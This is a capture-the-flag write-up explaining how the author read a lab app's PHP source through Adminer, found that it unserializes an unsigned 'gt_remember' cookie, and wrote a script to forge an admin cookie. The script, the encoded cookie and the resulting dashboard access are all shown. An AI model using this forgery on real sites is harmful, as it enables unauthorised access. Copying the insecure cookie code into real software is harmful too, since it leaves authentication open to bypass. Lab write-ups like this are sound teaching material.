# Challenge 10: 9 Beacons, 9 killswitchs , Save us

![Date](https://img.shields.io/badge/Date-26.12.2026-brightgreen.svg)  
![Value](https://img.shields.io/badge/Value-50-blue.svg) 

## Description 

Our lead from the previous challenge: [A Mysql Story,Dig the Base](https://github.com/BaadMaro/CTF/tree/main/PwnArena%20Operation%20Wrecking%20Ball/A%20Mysql%20Story%2CDig%20the%20Base)

- Database access via Adminer for the app http://162.243.90.43:44344/
- Local file read via our database via Adminer

## Detailed solution 

As tested in the previous challenge [A Mysql Story,Dig the Base](https://github.com/BaadMaro/CTF/tree/main/PwnArena%20Operation%20Wrecking%20Ball/A%20Mysql%20Story%2CDig%20the%20Base), let's continue with the local file read using our DB in Adminer.

`index.php /var/www/html/index.php`

```php
<?php

require __DIR__ . '/auth.php';

if (current_operator()) {
header('Location: dashboard.php');
exit;
}

$error = null;
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
$username = trim(isset($_POST['username']) ? $_POST['username'] : '');
$password = (string)(isset($_POST['password']) ? $_POST['password'] : '');
$row = find_operator($username);
if ($row && password_verify($password, $row['pass_hash'])) {
$_SESSION['operator'] = $row['username'];
$_SESSION['role'] = $row['role'];
$tok = new RememberToken($row['username'], $row['role']);
setcookie('gt_remember', base64_encode(serialize($tok)), time() + 2592000, '/');
header('Location: dashboard.php');
exit;
}
$error = 'Authentication failed.';
http_response_code(401);
}

?><!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>HOLLOWPOINT // operator access</title>
<link rel="stylesheet" href="assets/style.css">
</head>
<body class="auth">
<main class="card">
<div class="brand">HOLLOWPOINT</div>
<div class="sub">operator access</div>
<?php if ($error !== null): ?><div class="err"><?= htmlspecialchars($error) ?></div><?php endif; ?>
<form method="post" autocomplete="off">
<label>Operator</label>
<input type="text" name="username" autofocus>
<label>Passphrase</label>
<input type="password" name="password">
<button type="submit">Authenticate</button>
</form>
<div class="foot">restricted channel &middot; activity is recorded</div>
</main>
</body>
</html>
```

The cookie generation part 

```php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
$username = trim(isset($_POST['username']) ? $_POST['username'] : '');
$password = (string)(isset($_POST['password']) ? $_POST['password'] : '');
$row = find_operator($username);
if ($row && password_verify($password, $row['pass_hash'])) {
$_SESSION['operator'] = $row['username'];
$_SESSION['role'] = $row['role'];
$tok = new RememberToken($row['username'], $row['role']);
setcookie('gt_remember', base64_encode(serialize($tok)), time() + 2592000, '/');
header('Location: dashboard.php');
exit;
}
$error = 'Authentication failed.';
http_response_code(401);
}
```

The cookie is generated using the `RememberToken` class with the `username` and `role`. Its expiration time is set to `time() + 2592000`. This format is insecure because it's not encrypted or protected by strong verification.

Let's switch to `auth.php /var/www/html/auth.php`

```php
<?php

require_once __DIR__ . '/lib/RememberToken.php';
require_once __DIR__ . '/lib/db.php';

if (session_status() !== PHP_SESSION_ACTIVE) {
session_start();
}

if (empty($_SESSION['operator']) && !empty($_COOKIE['gt_remember'])) {
$raw = base64_decode($_COOKIE['gt_remember'], true);
if ($raw !== false) {
$tok = @unserialize($raw);
if ($tok instanceof RememberToken) {
$_SESSION['operator'] = $tok->getUsername();
$_SESSION['role'] = $tok->getRole();
}
}
}

function current_operator()
{
return isset($_SESSION['operator']) ? $_SESSION['operator'] : null;
}

function current_role()
{
return isset($_SESSION['role']) ? $_SESSION['role'] : null;
}
```

If we don't have a session and we have already set the `gt_remember` cookie, the code decodes the cookie and unserializes it to get the username and role to generate the session

```php
if (empty($_SESSION['operator']) && !empty($_COOKIE['gt_remember'])) {
$raw = base64_decode($_COOKIE['gt_remember'], true);
if ($raw !== false) {
$tok = @unserialize($raw);
if ($tok instanceof RememberToken) {
$_SESSION['operator'] = $tok->getUsername();
$_SESSION['role'] = $tok->getRole();
}
}
}
```

`/lib/RememberToken.php /var/www/html/lib/RememberToken.php`

```php
class RememberToken
{
protected $username;
protected $role;
protected $issued;

public function __construct($username = null, $role = null)
{
$this->username = $username;
$this->role = $role;
$this->issued = time();
}

public function getUsername()
{
return $this->username;
}

public function getRole()
{
return $this->role;
}

public function getIssued()
{
return $this->issued;
}
}
```

In the DB, we have operators with usernames and roles

<img width="887" height="404" alt="image" src="https://github.com/user-attachments/assets/6a6c5eba-465d-4790-977a-8ea7cd9a5f18" />

Now we can use the admin username with the admin role to generate the cookie using the RememberToken class with the username and role.

Here is a PHP code for it. 	It just combines all the parts

```php
<?php

class RememberToken
{
    protected $username;
    protected $role;
    protected $issued;

    public function __construct($username = null, $role = null)
    {
        $this->username = $username;
        $this->role = $role;
        $this->issued = time();
    }

    public function getUsername()
    {
        return $this->username;
    }

    public function getRole()
    {
        return $this->role;
    }

    public function getIssued()
    {
        return $this->issued;
    }
}

$username = "c3p0night";
$role = "admin";

$tok = new RememberToken($username, $role);

$serialized = serialize($tok);
$encoded = base64_encode($serialized);

echo "$encoded";
```

Output: 

```
TzoxMzoiUmVtZW1iZXJUb2tlbiI6Mzp7czoxMToiACoAdXNlcm5hbWUiO3M6OToiYzNwMG5pZ2h0IjtzOjc6IgAqAHJvbGUiO3M6NToiYWRtaW4iO3M6OToiACoAaXNzdWVkIjtpOjE3OTgzMTM3MzE7fQ==
```

Now let's add it to the `gt_remember` cookie via DevTools

We got access to dashboard

<img width="2548" height="1471" alt="image" src="https://github.com/user-attachments/assets/6181fe6d-de66-4304-9597-06b13661b81e" />

Implants tab `/implants.php`

<img width="1279" height="699" alt="image" src="https://github.com/user-attachments/assets/d35a2887-3fa4-4603-aa0e-0405b879ac72" />

The challenge name includes `Save us` so I Started deleting the beacons. After deleting all except `whiterose-laptop`, we got the flag

<img width="2559" height="1528" alt="image" src="https://github.com/user-attachments/assets/af8045c2-f38c-4555-82fb-82662937e8e9" />

## Flag

```
pwn{63efd11292d4e382680eb10639ee3a6d}
```

## Lead for next challenge

- Access to `whiterose-laptop` files in Implants http://162.243.90.43:44344/implants.php

